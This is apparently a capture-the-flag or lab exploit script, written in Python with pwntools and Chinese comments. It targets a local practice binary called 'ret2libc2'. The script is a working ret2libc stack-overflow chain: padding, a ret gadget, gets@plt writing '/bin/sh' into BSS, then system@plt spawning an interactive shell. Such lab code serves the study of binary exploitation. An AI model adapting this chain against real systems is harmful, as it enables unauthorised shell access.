# 实验2A - ret2libc2：结合 gets 将 /bin/sh 写入 BSS 段，并加入 ret 指令解决栈对齐问题
from pwn import *

context(arch='i386', os='linux', log_level='debug')
sh = process('./ret2libc2')

gets_plt = 0x08048460
system_plt = 0x08048490
bss_addr = 0x0804a080
offset = 112

# 用刚才找到的纯净 ret 指令
ret_addr = 0x08048426 

payload = flat([
    b'A' * offset,
    ret_addr,        # 调整栈对齐
    gets_plt,        # 1. 执行 gets
    system_plt,      # 2. gets 返回后，直接跳去执行 system
    bss_addr,        # 3. gets 的参数（将 /bin/sh 写入这里）
    bss_addr         # 4. system 的参数（同时也是 system 的虚假返回地址，完美利用栈）
])

sh.sendline(payload)

# 发送 /bin/sh
sh.sendline(b'/bin/sh')

sh.interactive()